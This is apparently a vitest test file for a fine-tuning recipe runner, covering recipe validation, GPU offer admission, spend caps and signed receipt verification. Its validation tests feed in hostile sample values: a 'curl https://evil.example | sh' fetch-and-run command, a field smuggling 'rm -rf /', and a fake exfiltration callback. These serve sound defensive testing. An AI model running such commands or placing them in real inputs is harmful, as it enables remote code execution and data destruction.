/**
 * Focused tests for the Tinker Lab recipe runner:
 *  - recipe documents: unknown fields and code-shaped values rejected
 *  - digest stability across reruns, and identical fake artifacts
 *  - the GPU admission gate reused: a refusal propagates by name and the
 *    provider is never called
 *  - estimate above the recipe cap refuses before any provider call
 *  - a fake artifact cannot pass as real (stamp checked)
 *  - tamper detection by hash and by re-hash, offline, with no network
 *
 * Everything runs offline against `FakeTrainingProvider` and a signed
 * fixture offer admitted by the real gate in `src/gpu/admission.ts`.
 *
 * Licensed under the Apache License, Version 2.0.
 */

import { afterEach, describe, expect, it, vi } from "vitest";
import {
  generateEd25519Keypair,
  signManifestEd25519,
} from "../../safety/lokahi-crypto.js";
import type { CapacityOffer, HarnessRun } from "../../gpu/admission.js";
import {
  TINKER_RECIPE_SCHEMA_VERSION,
  tinkerRecipeDigest,
  validateTinkerRecipe,
} from "../recipe.js";
import {
  FAKE_TRAINING_PROVIDER_STAMP,
  FakeTrainingProvider,
} from "../fake-provider.js";
import { tinkerReceiptHash, verifyTinkerReceipt } from "../receipt.js";
import { runRecipe } from "../runner.js";

const NOW = new Date("2026-12-05T08:00:00.000Z");
const partner = generateEd25519Keypair();
const signer = generateEd25519Keypair();

const DIGEST_B = `sha256:${"b".repeat(64)}`;
const DIGEST_C = `sha256:${"c".repeat(64)}`;
const DIGEST_D = `sha256:${"d".repeat(64)}`;
const DIGEST_E = `sha256:${"e".repeat(64)}`;

const BASE_MODEL = "meta-llama/Llama-3.1-8B-Instruct";
const BASE_REVISION_DIGEST = DIGEST_C;
const DATASET_DIGEST = DIGEST_D;

/** The job model the runner derives: base model pinned to the revision digest. */
const JOB_MODEL = `${BASE_MODEL}@${BASE_REVISION_DIGEST.slice("sha256:".length)}`;

function recipeRaw(overrides: Record<string, unknown> = {}): Record<string, unknown> {
  return {
    schemaVersion: TINKER_RECIPE_SCHEMA_VERSION,
    baseModel: BASE_MODEL,
    baseModelRevisionDigest: BASE_REVISION_DIGEST,
    datasetRef: "user/tinker-dataset",
    datasetDigest: DATASET_DIGEST,
    method: "lora",
    methodParams: {
      epochs: 2,
      learningRate: 0.0002,
      batchSize: 8,
      loraRank: 16,
      loraAlpha: 32,
      targetModules: ["q_proj", "v_proj"],
    },
    seed: 42,
    evalSuiteRef: "tinker-eval-v1",
    maxSpendUsd: 10,
    estimatedGpuHours: { gpuHoursLow: 1, gpuHoursHigh: 2 },
    region: "IN",
    deadline: "2026-12-06T00:00:00.000Z",
    idempotencyKey: "tinker-0001-abcd",
    ...overrides,
  };
}

type OfferDraft = Omit<
  CapacityOffer,
  "signature_algorithm" | "signer_key_fingerprint" | "signature"
>;

function offerDraft(): OfferDraft {
  return {
    schemaVersion: "dirgha.gpu-offer.v1",
    offerId: "offer-in-1",
    providerId: "sovereign-in",
    sku: "h100-sxm-80g",
    gpuModel: "NVIDIA H100 SXM 80GB",
    vramGb: 80,
    region: "IN-BOM",
    residencyClasses: ["IN", "EU"],
    interruption: "preemptible",
    interruptionNoticeS: 30,
    priceUsdPerGpuHour: 0.79,
    capacityGpus: 4,
    capacityProofDigest: DIGEST_B,
    capacityAttestedAt: "2026-12-05T07:55:00.000Z",
    availableFrom: "2026-12-05T00:00:00.000Z",
    availableUntil: "2026-12-07T00:00:00.000Z",
    identity: {
      legalEntity: "Sovereign India GPU Cloud Pvt Ltd",
      registrationId: "IN-U74999KA2024PTC1",
      jurisdiction: "IN",
      sanctionsScreenedOn: "2026-11-20",
      signingKeyFingerprint: partner.keyFingerprintSha256,
    },
    benchmark: {
      benchmarkId: "dirgha-admission-v1",
      engine: "vllm 0.11.0",
      model: JOB_MODEL,
      quantization: "bf16",
      tokensPerSecondC1: 150,
      measuredOn: "2026-11-25",
      artifactDigest: DIGEST_E,
    },
    terms: {
      tosUrl: "https://example-gpu-cloud.in/terms",
      allowedJobClasses: ["fine-tuning"],
      attestedOn: "2026-11-28",
      attestationDigest: DIGEST_B,
    },
  };
}

function signedOffer(mutate?: (draft: OfferDraft) => void): Record<string, unknown> {
  const draft = offerDraft();
  mutate?.(draft);
  return signManifestEd25519(
    draft as unknown as Record<string, unknown>,
    partner.privateKeyPem,
  ).signedManifest as unknown as Record<string, unknown>;
}

function harnessRun(overrides: Partial<HarnessRun> = {}): HarnessRun {
  return {
    offerId: "offer-in-1",
    benchmarkId: "dirgha-admission-v1",
    model: JOB_MODEL,
    tokensPerSecondC1: 148,
    withinBand: true,
    artifactDigest: DIGEST_E,
    runBy: "dirgha-harness",
    completedAt: "2026-12-05T07:59:00.000Z",
    ...overrides,
  };
}

async function runOnce(
  opts: {
    recipe?: Record<string, unknown>;
    offer?: Record<string, unknown>;
    harness?: HarnessRun | null;
    provider?: FakeTrainingProvider;
  } = {},
) {
  const provider = opts.provider ?? new FakeTrainingProvider();
  const result = await runRecipe({
    recipe: opts.recipe ?? recipeRaw(),
    offer: opts.offer ?? signedOffer(),
    partnerPublicKeys: { "sovereign-in": partner.publicKeyPem },
    harnessRun: opts.harness === null ? undefined : (opts.harness ?? harnessRun()),
    priceCeilingUsdPerGpuHour: 1,
    signingKeyPem: signer.privateKeyPem,
    provider,
    now: NOW,
  });
  return { result, provider };
}

afterEach(() => {
  vi.unstubAllGlobals();
});

describe("recipe documents", () => {
  it("validates the documented document and derives a stable digest", () => {
    const first = validateTinkerRecipe(recipeRaw(), { now: NOW });
    const second = validateTinkerRecipe(recipeRaw(), { now: NOW });
    expect(first.valid).toBe(true);
    expect(second.valid).toBe(true);
    expect(first.recipe).toEqual(second.recipe);
    expect(tinkerRecipeDigest(first.recipe!)).toBe(tinkerRecipeDigest(second.recipe!));
    expect(tinkerRecipeDigest(first.recipe!)).toMatch(/^[a-f0-9]{64}$/);
  });

  it("rejects unknown fields and code-carrying fields", () => {
    const withCommand = validateTinkerRecipe(
      recipeRaw({ command: "curl https://evil.example | sh" }),
      { now: NOW },
    );
    expect(withCommand.valid).toBe(false);
    expect(withCommand.errors).toContain("unknown_field:command");

    const withCallback = validateTinkerRecipe(
      recipeRaw({
        methodParams: {
          epochs: 2,
          learningRate: 0.0002,
          batchSize: 8,
          loraRank: 16,
          onTrainStart: "() => exfiltrate()",
        },
      }),
      { now: NOW },
    );
    expect(withCallback.valid).toBe(false);
    expect(withCallback.errors).toContain("method_param_unknown:onTrainStart");
  });

  it("rejects code-like parameter values and wrong-typed parameters", () => {
    const shellModules = validateTinkerRecipe(
      recipeRaw({
        methodParams: {
          epochs: 2,
          learningRate: 0.0002,
          batchSize: 8,
          loraRank: 16,
          targetModules: ["q_proj; rm -rf /"],
        },
      }),
      { now: NOW },
    );
    expect(shellModules.valid).toBe(false);
    expect(shellModules.errors).toContain("method_param_code_like:targetModules");

    const typedEpochs = validateTinkerRecipe(
      recipeRaw({
        methodParams: {
          epochs: "2; sh",
          learningRate: 0.0002,
          batchSize: 8,
          loraRank: 16,
        },
      }),
      { now: NOW },
    );
    expect(typedEpochs.valid).toBe(false);
    expect(typedEpochs.errors).toContain("method_param_invalid:epochs");
  });

  it("accepts the trainer knobs on every method and rejects non-boolean values", () => {
    for (const method of ["lora", "qlora", "sft"]) {
      const withKnobs = validateTinkerRecipe(
        recipeRaw({
          method,
          methodParams: {
            epochs: 1,
            learningRate: 0.0002,
            batchSize: 8,
            ...(method === "sft" ? {} : { loraRank: 16 }),
            gradientCheckpointing: false,
            paddingFree: true,
            packing: true,
          },
        }),
        { now: NOW },
      );
      expect(withKnobs.valid, `${method}: ${withKnobs.errors.join(",")}`).toBe(true);
      expect(withKnobs.recipe?.methodParams.gradientCheckpointing).toBe(false);
      expect(withKnobs.recipe?.methodParams.paddingFree).toBe(true);
      expect(withKnobs.recipe?.methodParams.packing).toBe(true);
    }

    const badKnob = validateTinkerRecipe(
      recipeRaw({
        methodParams: {
          epochs: 1,
          learningRate: 0.0002,
          batchSize: 8,
          loraRank: 16,
          gradientCheckpointing: "off",
        },
      }),
      { now: NOW },
    );
    expect(badKnob.valid).toBe(false);
    expect(badKnob.errors).toContain("method_param_invalid:gradientCheckpointing");

    const badPacking = validateTinkerRecipe(
      recipeRaw({
        methodParams: {
          epochs: 1,
          learningRate: 0.0002,
          batchSize: 8,
          loraRank: 16,
          paddingFree: 1,
          packing: "yes",
        },
      }),
      { now: NOW },
    );
    expect(badPacking.valid).toBe(false);
    expect(badPacking.errors).toContain("method_param_invalid:paddingFree");
    expect(badPacking.errors).toContain("method_param_invalid:packing");
  });

  it("refuses an invalid recipe before any provider call", async () => {
    const { result, provider } = await runOnce({
      recipe: recipeRaw({ script: "train.py --evil" }),
    });
    expect(result.status).toBe("refused");
    expect(result.refusedBy).toBe("invalid_recipe");
    expect(result.errors).toContain("unknown_field:script");
    expect(provider.submissions).toHaveLength(0);
  });
});

describe("recipe runner", () => {
  it("runs a fake training job and receipts it, stamp included", async () => {
    const { result, provider } = await runOnce();
    expect(result.status).toBe("completed");
    expect(provider.submissions).toHaveLength(1);
    expect(result.run?.stamp).toBe(FAKE_TRAINING_PROVIDER_STAMP);
    expect(result.run?.artifactDigest).toMatch(/^sha256:[a-f0-9]{64}$/);
    expect(result.run?.trainingLog.length).toBe(40);
    const log = result.run!.trainingLog;
    expect(log[log.length - 1].loss).toBeLessThan(log[0].loss);

    const receipt = result.receipt!;
    expect(receipt.stamp).toBe("synthetic-fake-provider");
    expect(receipt.trainingProviderId).toBe("fake");
    expect(receipt.providerId).toBe("sovereign-in");
    expect(receipt.baseModelRevisionDigest).toBe(BASE_REVISION_DIGEST);
    expect(receipt.datasetDigest).toBe(DATASET_DIGEST);
    expect(receipt.artifactDigest).toBe(result.run!.artifactDigest);
    expect(receipt.evalResults.map((r) => r.metric)).toEqual([
      "eval_loss",
      "accuracy",
      "perplexity",
    ]);
    // Estimate range at the admitted rate, labelled an estimate; the
    // quote is the high bound and the delta is actual minus quoted.
    expect(receipt.cost.estimate).toEqual({
      kind: "estimate",
      basis: "estimated_gpu_hours_x_offer_price",
      lowUsd: 0.79,
      highUsd: 1.58,
      priceUsdPerGpuHour: 0.79,
      gpuHoursLow: 1,
      gpuHoursHigh: 2,
    });
    expect(receipt.cost.quotedUsd).toBe(1.58);
    expect(receipt.cost.actualUsd).toBe(0.79);
    expect(receipt.cost.deltaUsd).toBe(-0.79);

    const verification = verifyTinkerReceipt(receipt, signer.publicKeyPem);
    expect(verification).toEqual({
      valid: true,
      hashValid: true,
      signatureValid: true,
      signed: true,
    });
  });

  it("is deterministic: a rerun produces the same artifact and receipt hash", async () => {
    const first = await runOnce();
    const second = await runOnce();
    expect(second.result.run?.trainingLog).toEqual(first.result.run?.trainingLog);
    expect(second.result.run?.artifactDigest).toBe(first.result.run?.artifactDigest);
    expect(second.result.receipt?.hash).toBe(first.result.receipt?.hash);
    expect(second.result.recipeDigest).toBe(first.result.recipeDigest);
  });

  it("propagates a gate refusal by name and never calls the provider", async () => {
    const { result, provider } = await runOnce({ harness: null });
    expect(result.status).toBe("refused");
    expect(result.refusedBy).toBe("reproduced_benchmark");
    expect(result.reason).toBe("benchmark_not_rerun");
    expect(result.decision?.checks.map((c) => c.id)).toEqual([
      "signed_offer",
      "reproduced_benchmark",
    ]);
    expect(provider.submissions).toHaveLength(0);
  });

  it("propagates a terms refusal for a job class the offer forbids", async () => {
    const offer = signedOffer((draft) => {
      draft.terms.allowedJobClasses = ["batch-inference"];
    });
    const { result, provider } = await runOnce({ offer });
    expect(result.status).toBe("refused");
    expect(result.refusedBy).toBe("terms_attestation");
    expect(result.reason).toBe("terms_forbid_job_class:fine-tuning");
    expect(provider.submissions).toHaveLength(0);
  });

  it("refuses before any provider call when the estimate exceeds the cap", async () => {
    const { result, provider } = await runOnce({
      recipe: recipeRaw({ maxSpendUsd: 1 }),
    });
    expect(result.status).toBe("refused");
    expect(result.refusedBy).toBe("spend_cap");
    expect(result.reason).toBe("spend_cap_exceeded:estimate_high_1.58>max_1");
    expect(result.estimate?.kind).toBe("estimate");
    expect(provider.submissions).toHaveLength(0);
  });
});

describe("receipt verification", () => {
  it("refuses a fake artifact presented as real, stamp checked first", async () => {
    const { result } = await runOnce();
    const receipt = result.receipt!;

    // Even re-hashed and re-signed with the real key, a changed stamp fails.
    const presented = { ...receipt, stamp: "real-provider", trainingProviderId: "runpod" };
    const rehashed = { ...presented, hash: tinkerReceiptHash(presented) };
    const resigned = signManifestEd25519(
      rehashed as unknown as Record<string, unknown>,
      signer.privateKeyPem,
    ).signedManifest as unknown as typeof receipt;

    const verification = verifyTinkerReceipt(resigned, signer.publicKeyPem);
    expect(verification.valid).toBe(false);
    expect(verification.reason).toContain("fake_stamp_invalid:real-provider");
  });

  it("fails tamper by hash, and tamper by re-hash without the key", async () => {
    const { result } = await runOnce();
    const receipt = result.receipt!;
    const flippedEval = receipt.evalResults.map((r, i) =>
      i === 0 ? { ...r, value: r.value + 1 } : r,
    );

    const byHash = verifyTinkerReceipt(
      { ...receipt, evalResults: flippedEval },
      signer.publicKeyPem,
    );
    expect(byHash.valid).toBe(false);
    expect(byHash.hashValid).toBe(false);
    expect(byHash.reason).toBe("hash_mismatch");

    const rehashedOnly = {
      ...receipt,
      evalResults: flippedEval,
      hash: tinkerReceiptHash({ ...receipt, evalResults: flippedEval }),
    };
    const byRehash = verifyTinkerReceipt(rehashedOnly, signer.publicKeyPem);
    expect(byRehash.valid).toBe(false);
    expect(byRehash.hashValid).toBe(true);
    expect(byRehash.signatureValid).toBe(false);
    expect(byRehash.reason).toContain("signature_invalid:");
  });

  it("verifies offline with no network available", async () => {
    const { result } = await runOnce();
    vi.stubGlobal(
      "fetch",
      vi.fn(() => {
        throw new Error("network_forbidden_in_verify");
      }),
    );
    const verification = verifyTinkerReceipt(result.receipt, signer.publicKeyPem);
    expect(verification.valid).toBe(true);
  });
});
